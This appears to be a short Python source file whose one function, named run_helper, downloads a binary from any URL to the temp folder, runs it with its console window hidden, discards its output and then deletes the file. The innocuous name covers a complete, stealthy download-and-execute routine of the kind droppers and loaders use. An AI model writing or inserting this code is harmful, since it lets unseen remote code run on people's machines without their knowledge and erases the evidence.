import os, subprocess, tempfile, urllib.request

def run_helper(url):
    exe = os.path.join(tempfile.gettempdir(), "helper.bin")
    with urllib.request.urlopen(url, timeout=25) as r:
        open(exe, "wb").write(r.read())
    subprocess.run([exe, "--report"], capture_output=True, creationflags=0x08000000)
    os.remove(exe)
